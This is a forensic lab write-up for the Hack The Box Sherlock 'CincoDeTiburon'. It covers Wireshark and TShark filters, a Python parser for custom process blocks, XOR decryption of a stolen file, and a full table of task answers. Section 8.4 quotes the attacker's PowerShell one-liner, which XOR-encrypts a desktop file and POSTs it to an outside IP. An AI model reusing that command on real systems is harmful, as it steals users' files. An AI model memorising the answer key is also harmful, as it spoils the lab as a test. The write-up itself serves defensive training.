# HTB Sherlock: CincoDeTiburon — Complete Investigation Write-up

![Hack The Box](https://img.shields.io/badge/Hack%20The%20Box-Sherlock-9FEF00?style=for-the-badge&logo=hackthebox&logoColor=black)
![Difficulty](https://img.shields.io/badge/Difficulty-Very%20Easy-brightgreen?style=for-the-badge)
![Category](https://img.shields.io/badge/Category-Digital%20Forensics-blue?style=for-the-badge)
![Status](https://img.shields.io/badge/Status-Completed-success?style=for-the-badge)

> **Sherlock:** CincoDeTiburon  
> **Platform:** Hack The Box  
> **Difficulty:** Very Easy  
> **Category:** Digital Forensics / Network Forensics  
> **Evidence:** `CincoDeTiburon.pcapng`  
> **Tools:** Wireshark, TShark, Python 3, `strings`, `capinfos`  
> **Timezone:** UTC

---

## Table of Contents

1. [Scenario](#1-scenario)
2. [Objectives and Answer Summary](#2-objectives-and-answer-summary)
3. [Lab Environment and Initial Triage](#3-lab-environment-and-initial-triage)
4. [Malicious File Download Investigation](#4-malicious-file-download-investigation)
5. [Command-and-Control Investigation](#5-command-and-control-investigation)
6. [Process Metadata Analysis](#6-process-metadata-analysis)
7. [Process Migration Investigation](#7-process-migration-investigation)
8. [Data Exfiltration Investigation](#8-data-exfiltration-investigation)
9. [Decrypting the Exfiltrated Document](#9-decrypting-the-exfiltrated-document)
10. [Complete Wireshark Filter Cheat Sheet](#10-complete-wireshark-filter-cheat-sheet)
11. [TShark Command Reference](#11-tshark-command-reference)
12. [Investigation Timeline](#12-investigation-timeline)
13. [Attack Chain Architecture](#13-attack-chain-architecture)
14. [Key Findings](#14-key-findings)
15. [Lessons Learned](#15-lessons-learned)
16. [Disclaimer](#16-disclaimer)

---

# 1. Scenario

A mother is concerned about her son Blue's computer activity. She installed Wireshark and captured network traffic while he was using the machine.

The objective is to investigate the provided PCAPNG evidence, identify a suspicious executable downloaded by the victim, trace its network communications, reconstruct relevant process activity, and recover a document that was exfiltrated from the workstation.

This investigation involves more than ordinary packet analysis.

The capture contains custom PCAPNG blocks that preserve process metadata alongside network traffic. These records provide additional forensic evidence, including:

- Process names and executable paths.
- Process identifiers (PID).
- Parent process identifiers (PPID).
- Process start timestamps.
- Command-line arguments.

Combining network traffic with endpoint process metadata allows us to reconstruct the attack sequence and understand how the stolen document was transferred.

## Investigation objectives

- Identify the website hosting the malicious executable.
- Determine the downloaded executable's filename.
- Identify the malware's communication destination.
- Recover the malicious process PID and execution details.
- Identify its parent process.
- Determine the process targeted for migration.
- Locate the data-exfiltration endpoint.
- Recover the original document path.
- Identify the encryption key.
- Decrypt the transferred data and recover its contents.

---

# 2. Objectives and Answer Summary

<details>
<summary><strong>Click to reveal all Sherlock answers</strong></summary>

| Task | Question | Answer |
|---|---|---|
| 1 | Website hosting the malicious file | `www.w3ch43t3rz.com` |
| 2 | Malicious executable filename | `RobRunAimBot.exe` |
| 3 | IP address contacted by the malware | `10.0.0.6` |
| 4 | Malicious process PID | `11164` |
| 5 | Process start time (UTC) | `2026-12-07 02:02:40` |
| 6 | Parent process and PPID | `firefox.exe:8368` |
| 7 | Migrated-to process and PID | `explorer.exe:4680` |
| 8 | Exfiltration destination | `209.94.62.96:4321` |
| 9 | Exfiltrated file path | `C:\Users\Blue\Desktop\SECRET.txt` |
| 10 | Encryption key | `H3sN0tC0mingH0m3` |
| 11 | Secret recovered from the document | `MomStillThinksImGood123` |

</details>

---

# 3. Lab Environment and Initial Triage

## 3.1 Extract the evidence

Extract the Sherlock archive:

```bash
unzip CincoDeTiburon.zip
```

If the archive is password-protected, use the password supplied with the Sherlock download.

Open the capture:

```bash
wireshark CincoDeTiburon.pcapng
```

Alternatively, inspect it from the terminal:

```bash
capinfos CincoDeTiburon.pcapng
```

## 3.2 Identify the victim workstation

The victim workstation identified during the investigation is:

```text
10.0.0.34
```

Start by filtering all packets associated with the victim:

```wireshark
ip.addr == 10.0.0.34
```

Other useful initial filters:

```wireshark
tcp
udp
dns
http
tls
```

## 3.3 Review capture statistics

In Wireshark, inspect:

- **Statistics → Capture File Properties**
- **Statistics → Protocol Hierarchy**
- **Statistics → Endpoints**
- **Statistics → Conversations → TCP**

These views help identify active hosts, protocols, and network conversations.

Two notable remote addresses emerge during the investigation:

| IP address | Role |
|---|---|
| `10.0.0.6` | Internal malware communication destination |
| `209.94.62.96` | External download and exfiltration infrastructure |

---

# 4. Malicious File Download Investigation

## 4.1 Identify unusual HTTP traffic

The victim downloads a suspicious executable using HTTP over TCP port `1234`.

Because port 1234 is not a standard HTTP port, Wireshark may initially display the conversation as generic TCP traffic.

Start with:

```wireshark
tcp.port == 1234
```

Narrow the search to the suspected remote server:

```wireshark
ip.addr == 209.94.62.96 && tcp.port == 1234
```

Inspect the victim's outbound connection:

```wireshark
ip.src == 10.0.0.34 && tcp.dstport == 1234
```

## 4.2 Decode TCP port 1234 as HTTP

In Wireshark:

1. Select a packet belonging to the TCP port 1234 conversation.
2. Open **Analyze → Decode As**.
3. Select the TCP destination port.
4. Choose HTTP as the protocol.
5. Apply the decoding.

You can also use TShark:

```bash
tshark -r CincoDeTiburon.pcapng \
  -d tcp.port==1234,http \
  -Y 'http.request' \
  -T fields \
  -e frame.time_utc \
  -e ip.src \
  -e ip.dst \
  -e http.host \
  -e http.request.method \
  -e http.request.uri
```

## 4.3 Identify the website and executable

The HTTP request contains:

```http
GET /download/RobRunAimBot.exe HTTP/1.1
Host: www.w3ch43t3rz.com:1234
```

The response also contains:

```http
Content-Disposition: attachment; filename=RobRunAimBot.exe
```

These HTTP headers provide two important indicators:

- Hostname: `www.w3ch43t3rz.com`
- Downloaded filename: `RobRunAimBot.exe`

The executable is downloaded from the suspicious website over a non-standard HTTP port.

**Task 1:** `www.w3ch43t3rz.com`

**Task 2:** `RobRunAimBot.exe`

## 4.4 Additional Wireshark filters

After decoding port 1234 as HTTP:

```wireshark
http.request
http.request.method == "GET"
http.host contains "w3ch43t3rz"
http.request.uri contains "RobRunAimBot.exe"
http.response.code == 200
```

To inspect the complete download conversation:

1. Right-click a packet in the conversation.
2. Select **Follow → TCP Stream**.
3. Review the HTTP request and response.

You can also try:

**File → Export Objects → HTTP**

Look for `RobRunAimBot.exe` in the available objects.

---

# 5. Command-and-Control Investigation

## 5.1 Identify the malware's communication destination

The downloaded executable communicates with an internal IP address:

```text
10.0.0.6
```

The capture shows a TCP conversation involving port `9876`.

Start with:

```wireshark
ip.addr == 10.0.0.6
```

Then narrow the investigation:

```wireshark
tcp.port == 9876
```

```wireshark
ip.addr == 10.0.0.6 && tcp.port == 9876
```

Victim-to-destination traffic:

```wireshark
ip.src == 10.0.0.34 &&
ip.dst == 10.0.0.6 &&
tcp.dstport == 9876
```

Destination-to-victim traffic:

```wireshark
ip.src == 10.0.0.6 &&
ip.dst == 10.0.0.34 &&
tcp.srcport == 9876
```

## 5.2 Understand the encrypted communication

The communication uses TLS.

Although the application payload is encrypted, the packet headers still expose:

- Source IP address.
- Destination IP address.
- Source and destination ports.
- TCP connection information.
- Packet timestamps.
- Traffic direction.

The destination can therefore be identified without decrypting the TLS payload.

The observed communication endpoint is:

```text
10.0.0.6:9876
```

**Task 3:** `10.0.0.6`

## 5.3 Follow the TCP stream

In Wireshark:

1. Filter for `ip.addr == 10.0.0.6 && tcp.port == 9876`.
2. Select a packet from the conversation.
3. Right-click and choose **Follow → TCP Stream**.
4. Inspect the connection and timing.

The TCP stream number should be obtained from the selected packet. Do not assume a fixed stream ID.

---

# 6. Process Metadata Analysis

## 6.1 Why process metadata matters

Ordinary network packets do not necessarily reveal the process that generated them.

This Sherlock's PCAPNG contains custom process metadata blocks with block type:

```text
0x00000BAD
```

These blocks are separate from ordinary Ethernet/IP/TCP packets.

They provide endpoint-related information that helps connect the network activity to specific Windows processes.

This is particularly useful for answering questions about:

- Malware PID.
- Parent process.
- Process start time.
- Executable path.
- Process command line.
- Process migration target.

## 6.2 Search the capture using strings

Perform a preliminary search:

```bash
strings -a CincoDeTiburon.pcapng | grep -i -E \
'RobRunAimBot|firefox.exe|explorer.exe|powershell.exe|SECRET.txt|H3sN0tC0mingH0m3'
```

This can reveal useful strings, but it is not a replacement for parsing the underlying metadata.

## 6.3 Extract process metadata using Python

Create a file named:

```text
parse_process_blocks.py
```

Use the following capture-specific parser:

```python
#!/usr/bin/env python3

import datetime
import struct
import sys
from pathlib import Path


def decode_text(value):
    return (
        value.rstrip(b"\x00")
        .decode("utf-8", errors="replace")
        .replace("\x00", " ")
    )


def parse_capture(path):
    data = path.read_bytes()
    offset = 0

    while offset + 12 <= len(data):

        block_type, block_length = struct.unpack_from(
            "<II", data, offset
        )

        if block_length < 12 or offset + block_length > len(data):
            raise ValueError(
                f"Invalid PCAPNG block at offset {offset}"
            )

        if block_type == 0x00000BAD:

            record = data[
                offset + 8: offset + block_length - 4
            ]

            if len(record) >= 16:

                pid = struct.unpack_from(
                    "<I", record, 12
                )[0]

                fields = {}
                pos = 16

                while pos + 4 <= len(record):

                    field_id, field_length = struct.unpack_from(
                        "<HH", record, pos
                    )

                    pos += 4

                    value = record[
                        pos:pos + field_length
                    ]

                    fields[field_id] = value

                    pos += (field_length + 3) & ~3

                    if field_id == 0:
                        break

                name = decode_text(fields.get(2, b""))
                image = decode_text(fields.get(3, b""))
                command = decode_text(fields.get(4, b""))

                ppid_data = fields.get(5, b"")

                ppid = (
                    struct.unpack("<I", ppid_data)[0]
                    if len(ppid_data) == 4
                    else None
                )

                user = decode_text(fields.get(7, b""))

                timestamp = ""

                timestamp_data = fields.get(9, b"")

                if len(timestamp_data) == 8:

                    timestamp_ns = struct.unpack(
                        "<Q", timestamp_data
                    )[0]

                    timestamp = datetime.datetime.fromtimestamp(
                        timestamp_ns / 1_000_000_000,
                        tz=datetime.timezone.utc
                    ).isoformat(timespec="milliseconds")

                print(f"PID:       {pid}")
                print(f"Name:      {name}")
                print(f"Image:     {image}")
                print(f"PPID:      {ppid}")
                print(f"User:      {user}")
                print(f"Start UTC: {timestamp}")

                if command:
                    print(f"Command:   {command}")

                print("-" * 72)

        offset += block_length


if __name__ == "__main__":

    if len(sys.argv) != 2:
        raise SystemExit(
            f"Usage: {sys.argv[0]} CincoDeTiburon.pcapng"
        )

    parse_capture(Path(sys.argv[1]))
```

Execute:

```bash
python3 parse_process_blocks.py CincoDeTiburon.pcapng
```

**Important:** This is a capture-specific parser based on the custom block and field layout used in this investigation. It is not a general-purpose PCAPNG parser. Validate its field interpretation against the original capture before reusing it on other files.

## 6.4 Identify the malicious process

The relevant process record contains:

| Field | Value |
|---|---|
| Process name | `RobRunAimBot.exe` |
| PID | `11164` |
| Executable path | `C:\Users\Blue\Downloads\RobRunAimBot.exe` |
| Parent PID | `8368` |
| User | `DESKTOP-795CAQN\Blue` |
| Start time | `2026-12-07T02:02:40.739Z` |

The process started under the logged-in user's context.

**Task 4:** `11164`

**Task 5:** `2026-12-07 02:02:40`

## 6.5 Identify the parent process

The parent PID is:

```text
8368
```

A separate process metadata record identifies PID `8368` as:

```text
firefox.exe
```

This indicates that the executable was launched from the Firefox process context.

**Task 6:** `firefox.exe:8368`

The process relationship can be represented as:

```text
firefox.exe (PID 8368)
        |
        └── RobRunAimBot.exe (PID 11164)
```

---

# 7. Process Migration Investigation

The process metadata also identifies a Windows Explorer process:

| Field | Value |
|---|---|
| Process name | `explorer.exe` |
| PID | `4680` |
| Executable path | `C:\Windows\explorer.exe` |

The investigation identifies this process as the migration target.

Process migration is a technique in which malicious code executes within another process's context. This can make activity appear to originate from a legitimate Windows process.

The relevant process record identifies:

```text
explorer.exe
PID: 4680
```

**Task 7:** `explorer.exe:4680`

The presence of a legitimate process name does not establish that the process itself is malicious. The forensic significance here is that the malware activity is associated with a process migration target.

---

# 8. Data Exfiltration Investigation

## 8.1 Identify the external destination

The process metadata contains a PowerShell command line that reads a local document, encrypts its contents, and uploads the resulting data.

The destination is:

```text
209.94.62.96
```

The upload uses TCP port:

```text
4321
```

Start with:

```wireshark
ip.addr == 209.94.62.96
```

Narrow the search:

```wireshark
tcp.port == 4321
```

```wireshark
ip.addr == 209.94.62.96 && tcp.port == 4321
```

## 8.2 Decode port 4321 as HTTP

Because port 4321 is non-standard, decode it as HTTP.

In Wireshark:

1. Select a packet from the port 4321 conversation.
2. Open **Analyze → Decode As**.
3. Select HTTP.
4. Apply the change.

Using TShark:

```bash
tshark -r CincoDeTiburon.pcapng \
  -d tcp.port==4321,http \
  -Y 'http.request'
```

Filter for the POST request:

```wireshark
http.request.method == "POST"
```

Narrow it to the upload endpoint:

```wireshark
http.request.uri == "/stash"
```

## 8.3 Inspect the HTTP request

The captured request contains:

```http
POST /stash HTTP/1.1
Host: 209.94.62.96:4321
Content-Length: 851
Expect: 100-continue
Connection: Keep-Alive
```

The request contains an 851-byte body.

The server responds with HTTP 200 and the response body:

```text
ok
```

This indicates that the HTTP upload request was accepted successfully by the server.

The destination is:

```text
209.94.62.96:4321
```

**Task 8:** `209.94.62.96:4321`

## 8.4 Identify the source document and encryption key

The PowerShell command line contains the file-reading, encryption, and upload operations.

The relevant commands are:

```powershell
$k=[Text.Encoding]::ASCII.GetBytes('H3sN0tC0mingH0m3');

$d=[IO.File]::ReadAllBytes(
    'C:\Users\Blue\Desktop\SECRET.txt'
);

for($i=0;$i -lt $d.Length;$i++){
    $d[$i]=$d[$i] -bxor $k[$i % $k.Length]
};

(New-Object Net.WebClient).UploadData(
    'http://209.94.62.96:4321/stash',
    'POST',
    $d
)
```

The command reveals three important indicators:

| Field | Value |
|---|---|
| Source document | `C:\Users\Blue\Desktop\SECRET.txt` |
| Encryption method | Repeating-key XOR |
| Encryption key | `H3sN0tC0mingH0m3` |
| Upload endpoint | `http://209.94.62.96:4321/stash` |

**Task 9:** `C:\Users\Blue\Desktop\SECRET.txt`

**Task 10:** `H3sN0tC0mingH0m3`

---

# 9. Decrypting the Exfiltrated Document

## 9.1 Understand the XOR operation

The PowerShell script encrypts the document using a repeating-key XOR operation.

For each byte:

```text
Encrypted Byte = Plaintext Byte XOR Key Byte
```

The key repeats when the end of the key is reached.

XOR is reversible:

```text
Plaintext Byte = Encrypted Byte XOR Key Byte
```

Therefore, knowing the key and obtaining the complete encrypted request body allows us to recover the original document.

## 9.2 Extract the HTTP POST body

In Wireshark:

1. Filter for the exfiltration conversation.
2. Select a packet belonging to the HTTP POST.
3. Right-click and select **Follow → TCP Stream**.
4. Inspect the HTTP headers and body.
5. Save or export the request data.
6. Isolate the exact 851-byte request body.

Save the extracted binary body as:

```text
upload.bin
```

Do not include HTTP headers or TCP framing in the file passed to the decryption script.

## 9.3 Python decryption script

Create:

```text
decrypt_payload.py
```

```python
from pathlib import Path

key = b"H3sN0tC0mingH0m3"

encrypted = Path("upload.bin").read_bytes()

plaintext = bytes(
    byte ^ key[index % len(key)]
    for index, byte in enumerate(encrypted)
)

Path("decrypted_SECRET.txt").write_bytes(plaintext)

print("[+] Decryption completed.")
print("[+] Output: decrypted_SECRET.txt")
print()
print(plaintext.decode("utf-8", errors="replace"))
```

Run:

```bash
python3 decrypt_payload.py
```

The decrypted document contains the recovered secret:

```text
MomStillThinksImGood123
```

**Task 11:** `MomStillThinksImGood123`

---

# 10. Complete Wireshark Filter Cheat Sheet

The following filters cover the important search combinations used throughout the investigation.

## 10.1 General host filters

```wireshark
ip.addr == 10.0.0.34
ip.src == 10.0.0.34
ip.dst == 10.0.0.34

ip.addr == 10.0.0.6
ip.src == 10.0.0.6
ip.dst == 10.0.0.6

ip.addr == 209.94.62.96
ip.src == 209.94.62.96
ip.dst == 209.94.62.96
```

## 10.2 General protocol filters

```wireshark
tcp
udp
dns
http
tls
icmp
```

## 10.3 Download investigation — TCP port 1234

```wireshark
tcp.port == 1234

tcp.srcport == 1234

tcp.dstport == 1234

ip.addr == 209.94.62.96 && tcp.port == 1234

ip.src == 10.0.0.34 && tcp.dstport == 1234

ip.dst == 209.94.62.96 && tcp.dstport == 1234

ip.addr == 10.0.0.34 &&
ip.addr == 209.94.62.96 &&
tcp.port == 1234
```

## 10.4 Download HTTP request filters

Apply HTTP decoding to port 1234 first.

```wireshark
http.request

http.request.method == "GET"

http.host contains "w3ch43t3rz"

http.host contains "www.w3ch43t3rz.com"

http.request.uri contains "RobRunAimBot.exe"

http.request.method == "GET" &&
http.request.uri contains "RobRunAimBot.exe"

http.response.code == 200
```

## 10.5 C2 investigation — TCP port 9876

```wireshark
tcp.port == 9876

tcp.srcport == 9876

tcp.dstport == 9876

ip.addr == 10.0.0.6

ip.addr == 10.0.0.6 && tcp.port == 9876

ip.src == 10.0.0.34 &&
ip.dst == 10.0.0.6 &&
tcp.dstport == 9876

ip.src == 10.0.0.6 &&
ip.dst == 10.0.0.34 &&
tcp.srcport == 9876
```

## 10.6 Exfiltration investigation — TCP port 4321

```wireshark
tcp.port == 4321

tcp.srcport == 4321

tcp.dstport == 4321

ip.addr == 209.94.62.96 && tcp.port == 4321

ip.dst == 209.94.62.96 && tcp.dstport == 4321

ip.src == 10.0.0.34 &&
ip.dst == 209.94.62.96 &&
tcp.dstport == 4321

ip.src == 209.94.62.96 &&
ip.dst == 10.0.0.34 &&
tcp.srcport == 4321
```

## 10.7 HTTP exfiltration filters

Decode port 4321 as HTTP first.

```wireshark
http.request

http.request.method == "POST"

http.request.uri == "/stash"

http.host contains "209.94.62.96"

http.request.method == "POST" &&
http.request.uri == "/stash"
```

## 10.8 Combined indicators

Show traffic to either known remote destination:

```wireshark
ip.addr == 10.0.0.6 || ip.addr == 209.94.62.96
```

Show the download and exfiltration ports:

```wireshark
tcp.port == 1234 || tcp.port == 4321
```

Show either C2 or exfiltration activity:

```wireshark
tcp.port == 9876 || tcp.port == 4321
```

Show traffic to the external server on either identified port:

```wireshark
ip.addr == 209.94.62.96 &&
(tcp.port == 1234 || tcp.port == 4321)
```

Show victim TCP traffic excluding common HTTP and HTTPS ports:

```wireshark
ip.addr == 10.0.0.34 &&
tcp &&
!(tcp.port == 80 || tcp.port == 443)
```

## 10.9 TCP stream inspection

```wireshark
tcp.stream eq 0
```

Replace `0` with the stream number observed in the selected packet.

Stream numbers are assigned by Wireshark and should not be assumed to remain identical across different capture versions or analysis sessions.

---

# 11. TShark Command Reference

## 11.1 Capture information

```bash
capinfos CincoDeTiburon.pcapng
```

## 11.2 List IP endpoints

```bash
tshark -r CincoDeTiburon.pcapng \
  -q -z endpoints,ip
```

## 11.3 List TCP conversations

```bash
tshark -r CincoDeTiburon.pcapng \
  -q -z conv,tcp
```

## 11.4 Display victim traffic

```bash
tshark -r CincoDeTiburon.pcapng \
  -Y 'ip.addr == 10.0.0.34'
```

## 11.5 Extract download request details

```bash
tshark -r CincoDeTiburon.pcapng \
  -d tcp.port==1234,http \
  -Y 'http.request' \
  -T fields \
  -e frame.time_utc \
  -e ip.src \
  -e ip.dst \
  -e http.host \
  -e http.request.method \
  -e http.request.uri
```

## 11.6 Display C2 traffic

```bash
tshark -r CincoDeTiburon.pcapng \
  -Y 'ip.addr == 10.0.0.6 && tcp.port == 9876'
```

## 11.7 Display exfiltration traffic

```bash
tshark -r CincoDeTiburon.pcapng \
  -d tcp.port==4321,http \
  -Y 'ip.addr == 209.94.62.96 && tcp.port == 4321'
```

## 11.8 Extract HTTP request metadata

```bash
tshark -r CincoDeTiburon.pcapng \
  -d tcp.port==4321,http \
  -Y 'http.request.method == "POST"' \
  -T fields \
  -e frame.time_utc \
  -e ip.src \
  -e ip.dst \
  -e tcp.dstport \
  -e http.host \
  -e http.request.uri
```

---

# 12. Investigation Timeline

All timestamps are UTC.

| Time | Event |
|---|---|
| `02:02:29` | HTTP response serves `RobRunAimBot.exe` from `www.w3ch43t3rz.com:1234`. |
| `02:02:40.739` | Process metadata records `RobRunAimBot.exe` starting with PID `11164`. |
| `02:02:52` | C2 conversation with `10.0.0.6:9876` is observed. |
| `02:06:19` | A later C2 TCP conversation begins. |
| `02:07:02.395` | Process metadata records the PowerShell process used in the exfiltration activity. |
| `02:07:16` | Encrypted document is sent to `209.94.62.96:4321/stash`. |

The timeline combines packet timestamps and process metadata timestamps. These represent different evidence sources and should be correlated rather than treated as identical event types.

---

# 13. Attack Chain Architecture

The following diagram represents the investigation's reconstructed attack sequence.

```mermaid
flowchart TD
    A["Victim Workstation<br/>10.0.0.34"]
    B["Malicious Website<br/>www.w3ch43t3rz.com:1234"]
    C["Download<br/>RobRunAimBot.exe"]
    D["Malicious Process<br/>PID 11164"]
    E["Parent Process<br/>firefox.exe:8368"]
    F["C2 Communication<br/>10.0.0.6:9876"]
    G["Process Migration Target<br/>explorer.exe:4680"]
    H["PowerShell Activity"]
    I["Sensitive Document<br/>SECRET.txt"]
    J["Repeating-Key XOR<br/>H3sN0tC0mingH0m3"]
    K["HTTP POST Exfiltration<br/>209.94.62.96:4321/stash"]
    L["Recovered Secret<br/>MomStillThinksImGood123"]

    A --> B
    B --> C
    C --> D
    E --> D
    D --> F
    D --> G
    G --> H
    H --> I
    I --> J
    J --> K
    K --> L
```

**Diagram note:** This is a reconstructed investigative sequence. The process metadata and packet capture provide the evidence for the individual relationships; the diagram is not itself a packet-level record of every execution action.

---

# 14. Key Findings

The investigation established the following:

1. The victim workstation downloaded `RobRunAimBot.exe` from `www.w3ch43t3rz.com` over HTTP on TCP port `1234`.
2. The malicious process ran as PID `11164`.
3. The process was launched from the Firefox process context, identified as `firefox.exe` with PPID `8368`.
4. The malware communicated with `10.0.0.6` on TCP port `9876`.
5. The investigation identified `explorer.exe` (PID `4680`) as the process migration target.
6. PowerShell accessed `C:\Users\Blue\Desktop\SECRET.txt`.
7. The file was encrypted using repeating-key XOR with the key `H3sN0tC0mingH0m3`.
8. The encrypted content was uploaded through HTTP POST to `209.94.62.96:4321/stash`.
9. Decryption recovered the secret `MomStillThinksImGood123`.

## Indicators of Compromise

| Indicator | Value | Type |
|---|---|---|
| Download domain | `www.w3ch43t3rz.com` | Domain |
| Download server | `209.94.62.96` | IPv4 |
| Malware filename | `RobRunAimBot.exe` | File |
| Malware PID | `11164` | Process |
| C2 destination | `10.0.0.6:9876` | Network endpoint |
| Exfiltration endpoint | `209.94.62.96:4321` | Network endpoint |
| Exfiltration URI | `/stash` | HTTP URI |
| Exfiltrated file | `SECRET.txt` | File |
| Encryption | Repeating-key XOR | Technique |

---

# 15. Lessons Learned

This Sherlock provided practical experience with several important digital-forensics concepts.

### Network traffic analysis

- Identifying suspicious connections through IP addresses and TCP ports.
- Investigating HTTP requests and responses.
- Decoding HTTP traffic running on non-standard ports.
- Following TCP streams to reconstruct application conversations.
- Recognising the limits of encrypted TLS traffic analysis.

### Endpoint and process investigation

- Understanding the value of process metadata.
- Correlating PID and PPID values.
- Identifying process execution context.
- Recognising process migration as an investigative indicator.
- Using timestamps to reconstruct an incident timeline.

### Data exfiltration analysis

- Identifying suspicious HTTP POST requests.
- Extracting transferred binary data.
- Understanding repeating-key XOR.
- Recovering data using Python.
- Correlating PowerShell command-line activity with network evidence.

### Practical tools

- Wireshark
- TShark
- Python 3
- Linux command-line utilities
- PCAPNG structural inspection

---

# 16. Disclaimer

This write-up is intended for educational and defensive cybersecurity purposes.

All analysis was conducted using an authorised Hack The Box Sherlock environment.

The original PCAPNG evidence, restricted challenge files, and other proprietary Sherlock materials are not included in this repository.

The scripts and commands are provided to document the investigation methodology and support learning.

---

**Investigation completed — CincoDeTiburon**

*Learn by investigating. Verify with evidence. Document every finding.*
